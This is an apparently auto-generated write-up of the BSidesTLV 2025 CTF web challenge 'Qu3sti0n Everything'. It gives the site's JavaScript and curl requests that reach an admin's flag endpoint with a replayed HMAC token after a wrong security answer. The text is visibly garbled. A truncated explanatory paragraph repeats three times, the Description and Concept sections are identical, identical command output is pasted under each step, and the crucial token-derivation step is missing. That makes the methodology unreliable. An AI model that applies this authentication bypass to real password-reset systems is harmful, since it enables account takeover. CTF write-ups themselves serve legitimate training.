# Qu3sti0n Everything

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-B1F1ABEB4095CB7D`
> Repository: Dvd848/CTFs
> Original path: 2025_BSidesTLV/Qu3sti0n_Everything.md
> Source: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2025_BSidesTLV/Qu3sti0n_Everything.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** 2025 BSidesTLV
**Difficulty:** 

## Description

The Admin misplaced his password again. Your mission is to help him recover it and unlock the reset process. But be warned: not everything is what it seems. Sometimes the answer hides in the body of the question itself, waiting for the sharp-eyed challenger to spot it. Think carefully, inspect everything, and trust nothing. Good luck… the Admin is counting on you.

## Concept

The Admin misplaced his password again. Your mission is to help him recover it and unlock the reset process. But be warned: not everything is what it seems. Sometimes the answer hides in the body of the question itself, waiting for the sharp-eyed challenger to spot it. Think carefully, inspect everything, and trust nothing. Good luck… the Admin is counting on you.

## Objective

Reproduce the documented solution for Qu3sti0n Everything and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Solution
- Solution (command 2)
- Solution (command 3)

## Tools

curl, python

## Phases

### exploitation: Solution

We arrive to a website called "Auth Replay: Mirror of Trust". It contains the following form: If we enter a username such as "test" and try to look it up, we receive a response that the user is not found. The sources contain the following Javascript code: This client-side JavaScript implements a multi-step authentication flow. It first looks up whether a username exists via /api/lookup, then fetches and displays that user's security question. After the user submits an answer, it sends the answer

Documented artifact:

      
        Step 1: Username Lookup
        
        Lookup

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/lookup' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin"}'
{"status":"user found"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/submit-answer' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin","answer":"blue"}'
{"error":"incorrect answer"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl -X POST https://bstlv25-qu3sti0n-everything.chals.io/api/get-flag -H 'Content-Type: application/json' --data-binary '{"username": "admin", "securityAnswer": "blue", "token": "36087bd1c6f11fe81665900bfb24fbd5f6917830ccb2e33e1c24e50e34ab94a6"}'
{"flag":"<REDACTED_FLAG>"}

### exploitation: Solution (command 2)

We arrive to a website called "Auth Replay: Mirror of Trust". It contains the following form: If we enter a username such as "test" and try to look it up, we receive a response that the user is not found. The sources contain the following Javascript code: This client-side JavaScript implements a multi-step authentication flow. It first looks up whether a username exists via /api/lookup, then fetches and displays that user's security question. After the user submits an answer, it sends the answer

```javascript
let currentUser = "";

async function lookupUser() {
    const username = document.getElementById("username").value.trim();
    const status = document.getElementById("lookupStatus");
    if (!username) return status.innerText = "Please enter a username.";

    const res = await fetch(`/api/lookup`, {
    method: "POST",
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username })
    });

    if (res.ok) {
    currentUser = username;
    status.innerText = "User found. Proceed to security question.";
    fetchQuestion(username);
    } else {
    status.innerText = "User not found.";
    document.getElementById("step2").classList.add("d-none");
    }
}

async function fetchQuestion(username) {
    const res = await fetch(`/api/security-question?username=${username}`);
    const data = await res.json();
    if (data.question) {
    document.getElementById("securityQuestion").innerText = data.question;
    document.getElementById("step2").classList.remove("d-none");
    }
}

async function submitAnswer() {
    const answer = document.getElementById("securityAnswer").value.trim();
    const status = document.getElementById("answerStatus");
    if (!answer) return status.innerText = "Please enter an answer.";

    const res = await fetch(`/api/submit-answer`, {
    method: "POST",
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({ username: currentUser, answer })
    });

    const data = await res.json();
    if (res.ok && data.token) {
    localStorage.setItem("auth_token", data.token);
    document.getElementById("tokenDisplay").innerText = data.token;
    status.innerText = "Correct answer! Token received.";
    document.getElementById("step3").classList.remove("d-none");
    document.getElementById("step4").classList.remove("d-none");
    } else {
    status.innerText = "Incorrect answer.";
    }
}

async function getFlag() {
    const token = <REDACTED_SECRET>"auth_token");
    const answer = document.getElementById("securityAnswer").value.trim();
    const status = document.getElementById("flagStatus");

    const res = await fetch(`/api/get-flag`, {
    method: "POST",
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify({
        username: currentUser,
        securityAnswer: answer,
        token: <REDACTED_SECRET>
    })
    });

    const data = await res.json();
    if (res.ok) {
    status.innerHTML = `🎉 FLAG: ${data.flag}`;
    } else {
    status.innerText = data.error || "Failed to retrieve flag.";
    }
}

//generate_token(username, answer)
// return hmac.new(key, data, hashlib.sha256).hexdigest()
```

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/lookup' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin"}'
{"status":"user found"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/submit-answer' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin","answer":"blue"}'
{"error":"incorrect answer"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl -X POST https://bstlv25-qu3sti0n-everything.chals.io/api/get-flag -H 'Content-Type: application/json' --data-binary '{"username": "admin", "securityAnswer": "blue", "token": "36087bd1c6f11fe81665900bfb24fbd5f6917830ccb2e33e1c24e50e34ab94a6"}'
{"flag":"<REDACTED_FLAG>"}

### exploitation: Solution (command 3)

We arrive to a website called "Auth Replay: Mirror of Trust". It contains the following form: If we enter a username such as "test" and try to look it up, we receive a response that the user is not found. The sources contain the following Javascript code: This client-side JavaScript implements a multi-step authentication flow. It first looks up whether a username exists via /api/lookup, then fetches and displays that user's security question. After the user submits an answer, it sends the answer

```javascript
//generate_token(username, answer)
// return hmac.new(key, data, hashlib.sha256).hexdigest()
```

**Expected:** ┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/lookup' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin"}'
{"status":"user found"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl 'https://bstlv25-qu3sti0n-everything.chals.io/api/submit-answer' -X POST -H 'Content-Type: application/json' --data-raw '{"username":"admin","answer":"blue"}'
{"error":"incorrect answer"}
...
┌──(user@kali3)-[/media/sf_CTFs/bsides/Qu3sti0n_Everything]
└─$ curl -X POST https://bstlv25-qu3sti0n-everything.chals.io/api/get-flag -H 'Content-Type: application/json' --data-binary '{"username": "admin", "securityAnswer": "blue", "token": "36087bd1c6f11fe81665900bfb24fbd5f6917830ccb2e33e1c24e50e34ab94a6"}'
{"flag":"<REDACTED_FLAG>"}

## Source

- Repository: `Dvd848/CTFs`
- Path: `2025_BSidesTLV/Qu3sti0n_Everything.md`
- Commit: `eaad41f2cb9679fd9be8ce6ab36018ec48008228`
- URL: https://github.com/Dvd848/CTFs/blob/eaad41f2cb9679fd9be8ce6ab36018ec48008228/2025_BSidesTLV/Qu3sti0n_Everything.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
